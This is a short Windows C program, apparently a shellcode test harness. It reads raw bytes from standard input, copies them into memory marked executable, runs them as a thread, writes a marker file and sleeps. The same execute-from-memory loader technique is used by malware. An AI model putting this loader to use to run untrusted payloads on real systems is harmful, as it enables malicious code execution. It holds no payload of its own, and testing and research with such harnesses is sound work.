#include <windows.h>
#include <stdlib.h>
int main(int argc, char **argv) {
  HANDLE in = GetStdHandle(STD_INPUT_HANDLE);
  DWORD cap = 8u * 1024u * 1024u, len = 0, n = 0;
  unsigned char *buf = (unsigned char*)malloc(cap);
  if (!buf) return 1;
  while (len + 1 < cap && ReadFile(in, buf + len, cap - len - 1, &n, NULL) && n > 0) len += n;
  if (len < 16) return 2;
  void *mem = VirtualAlloc(NULL, len, MEM_COMMIT | MEM_RESERVE, PAGE_EXECUTE_READWRITE);
  if (!mem) return 3;
  memcpy(mem, buf, len);
  HANDLE th = CreateThread(NULL, 0, (LPTHREAD_START_ROUTINE)mem, NULL, 0, NULL);
  if (!th) return 4;
  if (argc > 1 && argv[1] && argv[1][0]) {
    HANDLE f = CreateFileA(argv[1], GENERIC_WRITE, FILE_SHARE_READ, NULL, CREATE_ALWAYS, FILE_ATTRIBUTE_NORMAL, NULL);
    if (f != INVALID_HANDLE_VALUE) { DWORD w = 0; WriteFile(f, "1", 1, &w, NULL); CloseHandle(f); }
  }
  Sleep(600000);
  return 0;
}
